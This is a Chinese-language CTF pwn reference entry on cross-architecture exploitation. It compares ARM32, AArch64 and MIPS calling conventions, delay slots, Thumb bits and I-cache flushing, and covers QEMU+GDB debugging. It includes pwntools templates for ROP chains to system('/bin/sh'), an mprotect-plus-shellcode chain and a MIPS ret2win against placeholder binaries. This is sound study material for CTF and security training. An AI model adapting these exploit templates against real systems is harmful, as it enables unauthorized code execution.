---
id: cross-arch-arm-aarch64-mips-pwn
title: "跨架构 Pwn：ARM/AArch64/MIPS 调用约定、I-Cache 与 QEMU+GDB"
category: 02-Pwn
subcategory: cross-arch
summary: "对照 ARM/AArch64/MIPS 调用约定，给出 QEMU+GDB 调试与 I-Cache 刷新。"
glibc_versions: ["any"]
arch: [arm, arm64, mips, mipsel, i386, amd64]
platform: [linux]
primitives: [stack-overflow, register-control]
provides: [rop, shellcode, cross-arch-debug]
mitigations_bypass: [nx, aslr]
reliability: medium
verified_on: []
tags: [arm, aarch64, mips, mipsel, calling-convention, aapcs, o32, delay-slot, i-cache, cacheflush, qemu-user, gdb-multiarch, mipsrop]
sources:
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/stackoverflow/arm/rop.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/stackoverflow/mips/rop.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/modern.templates.for.shellcoding/README.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/modern.templates.for.shellcoding/template.aarch64.py"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/modern.templates.for.shellcoding/template.mips.py"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

跨架构题的第一判据是 ELF 的 `e_machine`、位宽、端序和 ABI（ARM EABI/Thumb、AArch64、MIPS O32/N32/N64），第二是调用约定与返回地址保存方式。不要直接把 x86-64 的 gadget 语义、syscall 号或 `syscall` 入口寄存器套到 RISC 架构上。

| 项目 | x86-64 SysV | i386 SysV（cdecl） | ARM32 AAPCS (EABI) | AArch64 AAPCS64 | MIPS O32 |
|---|---|---|---|---|---|
| 参数寄存器 | rdi, rsi, rdx, rcx, r8, r9 | 栈，右到左 | r0–r3，再入栈 | x0–x7，再入栈 | a0–a3，再入栈 |
| 返回值 | rax（高位常见 rdx） | eax（64 位 edx:eax） | r0（64 位 r0:r1） | x0 | v0（`$2`，64 位 v0:v1） |
| 返回地址 | 栈上 | 栈上 | lr（r14） | x30（lr） | `$ra`（`$31`） |
| 栈指针 / 对齐 | rsp，调用点 16 字节对齐 | esp | sp，AAPCS 公共接口 8 字节对齐 | sp，16 字节对齐 | sp/`$29`，8 字节对齐 |
| C 调用指令 | call/ret | call/ret | bl/blx，bx lr；Thumb 目标 bit0=1 | bl/blr，ret | jal/jalr，jr `$ra`；有延迟槽 |
| syscall 号 | rax | eax | r7（EABI；OABI 旧 ABI 为 swi 号） | x8 | `$v0`（`$2`） |
| syscall 入口 | syscall | int 0x80 | svc #0（旧 swi #0） | svc #0 | syscall |
| syscall 参数 | rdi,rsi,rdx,r10,r8,r9 | ebx,ecx,edx,esi,edi,ebp | r0–r6 | x0–x5 | a0–a3；多于 4 个放栈 |
| 附加约束 | `syscall` 破坏 rcx/r11 | ebx/esi/edi 多为 callee-saved | Thumb 地址置 1；block 数据对齐 | x18 平台寄存器、BTI/PAC 需检查 | 跳过分支后的延迟槽指令；O32/N64 不可混用 |

MIPS O32 的详细特征（与常见 `mipsel` 题目对应）：

- 函数参数前四个在 `$a0`–`$a3`（`$4`–`$7`），第五个起在栈上；调用者为前四个参数保留 16 字节 home 区，通常第五个参数位于 `16($sp)`。返回地址在 `$ra`，函数用 `jr $ra` 返回，**其后的延迟槽指令会先执行**。
- **所有分支/跳转都有延迟槽**：`beq/bne/j/jal/jalr/jr` 后面的指令无论分支是否跳转都会执行。ROP 中 `jr $ra` 后的指令若是 `nop` 则无害，若是 `addiu $sp,...` 或寄存器操作则会实际改变上下文，必须逐条计入。
- **PIC 函数地址寄存器**：MIPS PIC 调用常用 `$t9` 保存目标地址（`jalr $t9`），`$gp` 是 GOT 指针；如果伪造调用栈，需留意 gadget 对 `$t9`/`$gp` 的假设。`mipsrop.py` 是 IDA 常用来找 MIPS gadget 的插件（如 `mipsrop.find("move $t9,$s2")`、`mipsrop.stackfinder()`、`mipsrop.tail()`）。
- **I-Cache 与 D-Cache 分离**：把 shellcode 写入内存（D-Cache 可见）不等于 I-Cache 会立即取到新指令。真实 MIPS 需用 `cacheflush(2)`（或用工具链的 `__builtin___clear_cache`/libc cacheflush，cache 标志以 `<asm/cachectl.h>` 的定义为准）刷新指令缓存；只调用 `sleep` 的办法依赖某些 QEMU/旧环境的行为，不应作为真机通用保证。

ARM32/AArch64 的关键识别点：

- ARM32 ELF 可能混合 ARM 与 Thumb；Thumb 地址最低位必须为 1 才能被 `bx/blx` 识别为 Thumb；用 `readelf -A`/`objdump -d` 看 `Tag_CPU_arch`、`Tag_THUMB_ISA_use`、映射符号的低位。
- AArch64 没有 x86 的 `syscall; ret`；系统调用用 `svc #0`，返回后继续执行紧随其后的指令。ROP 中多用 `ldp x29, x30, [sp], #...; ret` 等 gadget，ARM64 函数返回要靠 `ret`（从 x30）。
- AArch64 栈必须 16 字节对齐（`sp & 0xf == 0`）；`bl`/`blr` 不把返回地址压栈而是写入 x30；`sp` 不能直接作为普通寄存器参与某些指令，gadget 控制更依赖 `ldp`/`mov`。
- 现代 ARM/AArch64 可能启用 BTI/PAC（GNU property、`-mbranch-protection=...`）；间接跳转目标需要合法 landing pad（BTI），PAC 会认证 x30。先检查 ELF 属性和运行环境，再判断普通 ROP 是否可用。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

**统一流程**：识别架构/端序/ABI → 跑 `checksec` 与 `file`/`readelf -h -A` → 找溢出偏移（`cyclic` 在跨架构下仍可用，但宽度为指针宽度）→ 确定返回寄存器/控制流入口 → 找 gadget/可用函数 → 生成对应端序的 payload → 用 QEMU+GDB 单步确认。

- **端序**：MIPS 大端（`mips`）和小端（`mipsel`）的地址、指令、栈字打包全部不同。pwntools 必须设 `context.endian="little"`/`"big"`，并按 `arch="mips"` 或 `"mipsel"` 选择；`p32/p64` 会随 `context.endian` 变化。ARM 通常 little-endian（`arm`/`aarch64`），Be-8 需另行指定 `context.endian="big"`。
- **ARM32 ROP**：`pop {r0, r4, pc}` 这类 gadget 可同时装载 r0 与 PC，随后返回地址链里的 `system` 要按“r0 = binsh”构造。Thumb 下返回 PC 的 bit0 必须为 1（对 Thumb 函数/入口），但栈上的 qword/word 仍是对齐的；如果地址是 Thumb 入口，使用 `p32(addr | 1)`。无 PIE 且静态链接的 ARM 二进制中可找 `pop {r0, r4, pc}`、`pop {r0, pc}`、`pop {r1, pc}`、`pop {r3, pc}` 及字符串 `/bin/sh`；有 PIE 先泄露基址。
- **AArch64 ROP**：常见 `ret` 用 x30；需要设置 x0–x2 调 `mprotect`/`read` 时，优先找 `ldp x0, x1, [sp, #...]` 载入，或使用 `__libc_csu_init` 风格的 `ldr x3,[x21,x19,lsl#3]; mov x2,x22; mov x1,x23; mov w0,w24; blr x3; ...` 序列。注意 `mov w0,w24` 会零扩展低 32 位，若第一参是 >4GB 的指针不要用它。AArch64 的 ARM32 运行态（AArch32）与 AArch64 不是同一种 ABI；如果目标有 AArch32 兼容模式，切模式同样要准备低地址栈/代码并处理缓存与入口，不能直接套 x86 `retfq` 的字节布局。
- **MIPS ROP**：给 `$ra` 覆盖目标地址后，`jr $ra` 的延迟槽会执行；ROP 链本质上是“每次跳转前执行一条延迟槽”。常用路线是控制 `$s0`–`$s7` 等 callee-saved 寄存器，再用 `move $t9,$sX; jalr $t9` 型 gadget 间接跳转。调用 libc `system` 时第一个参数在 `$a0`，可通过 `jalr` 前位于延迟槽或前序 gadget 的 `move $a0,...` 设置。若通过 `syscall` 做 ORW，syscall 号在 `$v0`，参数在 `$a0`–`$a3`；shellcode 经过 `syscall` 分支/跳转时同样考虑延迟槽。
- **QEMU user 与 sysroot**：动态链接的跨架构 ELF 需要 `qemu-arm/qemu-aarch64/qemu-mipsel` 的 `-L SYSROOT` 指向对应 sysroot，否则 loader 找不到 libc 或加载了宿主错误库。静态链接不依赖 sysroot，但需确认二进制确实 static。用 `-strace` 或 `QEMU_STRACE=1` 看 guest syscall、文件打开和信号；`-g PORT` 让 QEMU 在启动阶段暂停并监听 GDB remote protocol。
- **GDB 连接**：`gdb-multiarch` 需 `set architecture` 为 `arm`/`aarch64`/`mips`，MIPS 还要 `set endian little|big`（按目标）；`target remote :PORT`。QEMU 先启动并等待连接，再启动 GDB；断点/单步在 QEMU user 中通过 remote stub 工作。若二进制被 strip，用 `add-symbol-file` 加载分离调试符号；PIE 地址在 guest 装载后按实际基址重定位，先用 `info files`/映射或入口断点读基址。
- **I-Cache 刷新的实践**：写入 shellcode 后先确认映射可执行（否则 `mprotect`/`mmap`），再调用 cacheflush；在 GDB 中用 `x/i ADDR`（会读指令内存）与单步 `si` 对照，避免把“x/i 看着对、执行仍旧指令”误判成 payload 错位。QEMU TCG 对自修改代码通常会做 TB invalidation，但不同版本和真实硬件行为不同，不要只靠模拟器结论。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**ARM32 `system("/bin/sh")` 链（非 PIE、静态或已获得基址）**：

```python
from pwn import *
context.update(arch="arm", os="linux", endian="little")
elf = context.binary = ELF("./arm_vuln", checksec=False)
io = process(["qemu-arm", "-L", "/usr/arm-linux-gnueabihf", "./arm_vuln"])
OFF = 112                         # 由 cyclic 实测，注意 4 字节指针
POP_R0_R4_PC = 0x20904            # ROPgadget / 目标反汇编确认
SYSTEM = elf.sym["system"]
BINSH = next(elf.search(b"/bin/sh\x00"))
payload = flat(b"A" * OFF, POP_R0_R4_PC, BINSH, 0, SYSTEM)
io.sendline(payload)
io.interactive()
```

Thumb 入口要把对应地址加 1：`thumb_system = SYSTEM | 1`；ARM 与 Thumb 的 gadget 不能混用未检查的地址低位。64 位 ARM（AArch64）上同类链改为 `x0 = binsh` 后 `ret` 到 `system`，并用 `ldp x0, x1, [sp, #...]`/`ret` 组装；在 AArch32 兼容模式下不能直接使用 AArch64 的 x30 约定。

**AArch64 `mprotect` + shellcode 的 pwntools 模板（占位 gadget 必须现场替换）**：

```python
from pwn import *
context.update(arch="aarch64", os="linux", endian="little")
elf = context.binary = ELF("./a64_vuln", checksec=False)
io = process(["qemu-aarch64", "-L", "/usr/aarch64-linux-gnu", "./a64_vuln"])
sc = asm(shellcraft.aarch64.linux.sh())  # 或 execve("/bin/sh")，目标是否允许 execve 需先确认
# 下面假设已找到：pop x0/x1/x2/ret 或 ldp x0,x1,[sp],#16 等 gadget；用 ROP(elf) 搜索更可靠
pop_x0 = 0x400abc
pop_x1 = 0x400ac0
pop_x2 = 0x400ac4
ret_gadget = 0x400ac8
BSS = elf.bss() & ~0xfff
rop = flat([
    pop_x0, BSS,
    pop_x1, 0x1000,
    pop_x2, 7,
    elf.plt["mprotect"],
    ret_gadget,
    BSS + 0x400,             # 这里预放 shellcode 的地址
])
io.sendline(cyclic(72) + rop)  # 偏移 72 仅为示意，必须实测
```

**MIPS O32 ROP/ret2text 与端序**：

```python
from pwn import *
context.update(arch="mips", os="linux", endian="little")  # mipsel；大端用 "big"
elf = context.binary = ELF("./mips_vuln", checksec=False)
io = process(["qemu-mipsel", "-g", "1234", "-L", "/usr/mipsel-linux-gnu", "./vuln"])
OFF = 36                          # 例：缓冲区在 $sp+0x18、saved ra 在 $sp+60 => 60-0x18
WIN = elf.sym["ret2win"]
io.send(b"A" * OFF + p32(WIN))
```

有 `jalr` 间接调用的 MIPS 链要记住延迟槽：`payload` 中 gadget 地址之后紧跟的 4 字节首先作为延迟槽指令或由 gadget 自身消费；用 `mipsrop.find` 找 “设置参数 + 跳转” 的完整 gadget，虚拟地址计算与普通 ROP 不同时，按 `$ra`/`$s*` 控制链重建，不要直接套 ARM 的 `pop {pc}` 语义。

**QEMU + GDB 联调命令**：

```bash
# 1) 准备交叉编译/运行环境（例：Debian/Ubuntu 包名）
sudo apt install qemu-user gdb-multiarch binutils-mipsel-linux-gnu binutils-aarch64-linux-gnu
# 2) 先启动 QEMU 并等待 GDB
qemu-mipsel -g 1234 -L /usr/mipsel-linux-gnu ./vuln
# 3) 另开终端连接
gdb-multiarch -q ./vuln \
  -ex 'set architecture mips' \
  -ex 'set endian little' \
  -ex 'target remote :1234'
# GDB 内：b *main / c / si / x/10i $pc / info registers sp ra a0 a1 a2 v0
```

AArch64 用 `qemu-aarch64 -g 1234 -L /usr/aarch64-linux-gnu ./vuln`，GDB 中 `set architecture aarch64`；ARM32 用 `qemu-arm -g 1234 -L /usr/arm-linux-gnueabihf ./vuln`，GDB 中 `set architecture arm`。在目标里确认 I-Cache 刷新后，再单步执行新写入的代码：

```c
/* MIPS 用户代码：按工具链头文件调用 cacheflush，勿把 cache 标志写死成别的架构值 */
#include <asm/cachectl.h>
extern int cacheflush(void *addr, int nbytes, int cache);
cacheflush((void *)SHELLCODE_ADDR, SHELLCODE_LEN, BCACHE);
/* 或编译期使用 __builtin___clear_cache((char *)start, (char *)end); */
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| QEMU 启动即报 loader/找不到 libc | 动态 ELF 缺 `-L` sysroot，或 sysroot 架构/版本不匹配 | 用 `file` 确认目标架构，`qemu-* -L /usr/<triple> ./vuln`；静态编译则检查没有残缺动态段 |
| GDB 连上但寄存器/断点语义不对 | `set architecture` 或 endian 未设；把 Thumb 地址当 ARM 地址；MIPS 延迟槽被忽略 | 显式设置 `architecture`/`endian`；Thumb 目标地址 `|1`；在 `jr`/`jalr` 后用 `si` 观察延迟槽 |
| ARM64 在返回/函数调用处崩 | SP 未 16 字节对齐、x30 被覆盖、x18 被破坏，或 BTI/PAC 启用 | 检查 `$sp & 0xf`；保存/恢复 x29/x30；不碰 x18；查看 ELF property 与 `readelf -n`，必要时换兼容 gadget/目标 |
| MIPS 写进去的 shellcode 执行旧指令/非法指令 | I-Cache 未刷新；端序写反；shellcode 与数据混在只读页 | 调 `cacheflush`/`__builtin___clear_cache`；`context.endian` 与 ELF 一致；mprotect 后确认页可写可执行；GDB `x/i`/`si` 核对 |
| QEMU 能跑但 GDB 单步卡住或看不到符号 | `-g` 未等 GDB 连接、`gdb-multiarch` 架构不对、二进制被 strip/PIE 基址未重定位 | 先启动 qemu 确认端口监听，再 `target remote`；用匹配架构的 GDB；加载分离符号；按入口/已泄露基址设置断点 |
